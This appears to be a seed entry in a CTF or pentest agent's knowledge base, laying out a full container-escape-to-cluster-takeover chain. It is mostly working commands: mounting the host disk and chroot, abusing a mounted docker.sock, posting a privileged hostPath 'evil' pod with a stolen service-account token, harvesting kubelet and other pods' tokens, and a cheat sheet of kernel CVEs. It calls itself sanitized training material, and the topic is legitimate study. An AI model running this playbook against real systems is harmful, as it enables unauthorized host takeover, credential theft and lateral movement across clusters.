# [seed] Container escape → host root (cap_sys_admin / privileged container / docker.sock)

## Scenario category
Pentest / cloud native / container security

## Target overview
You have a shell inside a container (via an app flaw / exposed Jenkins / or RCE on K8s) and need to escape to the host, then pivot to control the whole K8s cluster.

## Full execution chain

1. First thing after entering the container, recon
   ```bash
   id                                    # are you root?
   cat /proc/self/status | grep CapEff   # check capabilities
   capsh --print                         # same, friendlier
   ls -la /var/run/docker.sock           # is the Docker socket mounted?
   mount | grep -v proc                  # which host directories are mounted
   cat /proc/1/cgroup                    # docker / containerd / kubepods?
   env | grep -i 'kube\|docker\|aws\|az' # service account / metadata token
   ls /var/run/secrets/kubernetes.io/serviceaccount/  # K8s SA token
   ```
2. Pick an escape path based on the findings:

   **Path A: privileged container (`--privileged`)**
   ```bash
   # Mount the host disk directly
   mkdir /host && mount /dev/sda1 /host
   chroot /host
   # You are now host root
   ```

   **Path B: cap_sys_admin / cap_dac_read_search**
   ```bash
   # Exploit the release_agent bypass (CVE-2022-0492 class)
   # Use cap_sys_admin to mount directly
   ```

   **Path C: docker.sock mounted**
   ```bash
   docker -H unix:///var/run/docker.sock run -v /:/host alpine chroot /host bash
   ```

   **Path D: K8s SA token has excessive permissions**
   ```bash
   TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
   kubectl --token=$TOKEN auth can-i --list
   # If you can create pods → start a privileged pod with hostPID/hostNetwork/hostPath to escape
   ```

   **Path E: kernel exploit (Dirty Pipe / Dirty COW / OverlayFS)**
   ```bash
   uname -a               # check the kernel version
   # Pick a ready-made exploit for the corresponding CVE
   ```

3. After escaping, find the next hop on the host
   - kubelet credentials (/var/lib/kubelet)
   - container runtime socket (containerd / dockerd)
   - other pods' tokens
   - hostNetwork → direct access to all cluster service IPs
4. Spread laterally across the whole K8s

## Pitfall log

| Problem | Cause | Fix | Time spent |
|------|------|---------|------|
| Container is non-root, capabilities all empty | Good application-layer hardening | Look for setuid binaries / kernel exploits / flaws outside the container | hours |
| docker.sock visible but unreadable | Socket is root:root 660 | Add the current uid to the docker group (if a setgid program exists) or exploit another container | 30min |
| Privileged pod started but image pull fails | Internal cluster with an internal docker registry | Use an image already in the cluster (pick any under kube-system) | 20min |
| K8s SA token has no permissions | The default SA is usually default/restricted | Try list pods → find a pod with cluster-admin → steal its SA token | 1h |
| No common tools after chroot | Host is a minimal distro | mount /proc /dev /sys before chroot; or operate on /host directly from the original ns | 30min |
| Cluster has PodSecurity Standards | The restricted policy forbids hostPath / privileged | Check whether some namespace's admission config is lax; find an SA with deployment-create permission | hours |

## Toolchain findings

- **deepce** automates container escape detection (a single sh script, no dependencies)
- **kdigger** Kubernetes/container recon tool with structured output
- **peirates** a TUI dedicated to K8s pentesting
- **kube-hunter** by Aqua, scans clusters for security issues
- **botb (break out the box)** an old-school container escape tool
- **cdk** the Swiss Army knife of container pentesting (a Chinese project covering Chinese cloud vendors)

## Key code/commands

One-shot self-check:

```bash
# Pull deepce (no dependencies)
wget https://github.com/stealthcopter/deepce/raw/main/deepce.sh
chmod +x deepce.sh
./deepce.sh
# output: N escape paths detected
```

Escaping with a K8s SA token by starting a privileged pod:

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc

# Check permissions
curl -sk --header "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -X POST -d '{"spec":{"namespace":"default"}}'

# If you can create pods, use hostPath to mount the host
cat <<EOF > evil-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: evil
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: evil
    image: alpine
    command: ["/bin/sh","-c","sleep 999999"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host
  volumes:
  - name: host
    hostPath:
      path: /
EOF

curl -sk --header "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/yaml" \
  -X POST $APISERVER/api/v1/namespaces/default/pods \
  --data-binary @evil-pod.yaml

# Then exec into the evil pod and chroot /host
```

CVE-2022-0492 exploitation (cap_sys_admin + no user namespace):

```bash
# See https://github.com/PaloAltoNetworks/cve-2022-0492
# Core: mount cgroup → write release_agent → trigger an empty cgroup → execute in host context
```

## Improvement suggestions for this package

- `CTF-Sandbox-Orchestrator/competition-agent-cloud/` already exists; suggest adding `references/k8s-attack-paths.md`
- attack-chain should add a complete "container escape → cluster takeover" path example
- Add deepce / kdigger / peirates to bootstrap-manifest

## Reusable patterns/script snippets

**Container escape 5-path cheat sheet**:

```text
1. Privileged container  → mount /dev/sda1 /host && chroot /host
2. cap_sys_admin        → CVE-2022-0492 (release_agent) / mount cgroups yourself
3. docker.sock          → docker run -v /:/host alpine chroot /host
4. K8s SA + permissions → start a hostPath/privileged pod
5. Kernel CVE           → DirtyPipe (CVE-2022-0847) / DirtyCred (CVE-2022-2588) / OverlayFS (CVE-2023-0386)
```

**Must-check after escaping**:

```text
- /var/lib/kubelet/pods/        → steal other pods' SA tokens
- /var/lib/docker/              → see the running container list
- ip addr                        → with hostNetwork, hit service IPs directly
- crictl ps                      → containerd container list
- ps -ef --forest                → find kubelet / dockerd launch args (with tokens)
```

## Evolution actions
- [ ] Add k8s-attack-paths.md to CTF-Sandbox-Orchestrator/competition-agent-cloud
- [ ] Add container escape → cluster takeover path to attack-chain
- [ ] Add deepce/kdigger/peirates to bootstrap-manifest

## Environment info
- Attack position: inside a container (any shell entry works)
- Target: K8s 1.24+ / Docker 20+ / containerd 1.6+
- Kernel: depends on target; watch the CVE-2022-0492 / CVE-2022-0847 / CVE-2023-0386 time windows

## Sanitization requirements
This entry is seed data written from public container/K8s security research and involves no real cluster.
